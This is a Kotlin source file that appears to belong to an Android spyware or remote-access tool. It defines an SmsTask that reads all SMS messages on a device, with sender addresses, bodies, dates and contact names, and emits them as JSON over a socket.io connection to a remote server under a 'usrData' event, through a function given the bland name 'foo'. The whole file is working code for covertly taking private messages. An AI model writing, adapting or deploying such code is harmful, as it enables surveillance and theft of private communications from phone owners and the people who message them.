package mr.suraj.tasks

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.net.Uri
import androidx.core.content.ContextCompat
import com.google.gson.Gson
import io.socket.client.Socket
import mr.suraj.models.Sms
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.*
import kotlin.collections.ArrayList
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

class SmsTask(private val ctx: Context, private var arg1: Int = 100, private val socket: Socket) : BaseTask(ctx) {

    private fun getAllSms(): ArrayList<Sms> {

        val smsList = ArrayList<Sms>()
        val smsUri = Uri.parse("content://sms/")
        val cur = ctx.contentResolver.query(smsUri, null, null, null, "date DESC") ?: return smsList

        while (cur.moveToNext() && arg1 > 0) {
            val address = cur.getString(cur.getColumnIndex("address"))
            val body = cur.getString(cur.getColumnIndexOrThrow("body"))
            val type = cur.getString(cur.getColumnIndex("type"))
            val millis = cur.getString(cur.getColumnIndex("date"))
            val threadId = cur.getString(cur.getColumnIndex("thread_id"))
            val id = cur.getString(cur.getColumnIndex("_id"))

            val formatter = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.ENGLISH)
            val d = Date(millis.toLong())
            val date = formatter.format(d)


            val sms = Sms(id, threadId, address, getContactName(address), body, date, type)
            smsList.add(sms)
        }

        cur.close()
        arg1--

        return smsList
    }

    private fun getJSON(list: ArrayList<Sms>): String {
        return Gson().toJson(list)
    }

    private fun uploadSms(): String {
        return getJSON(getAllSms())
    }

    suspend fun execute() = withContext(Dispatchers.IO) {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) foo(uploadSms())
        else requestPermissions()
    }

    private fun foo(str: String) {
        val data = JSONObject()
        data.put("sms", str)
        data.put("dataType", "sms")

        socket.emit("usrData", data)
    }
}
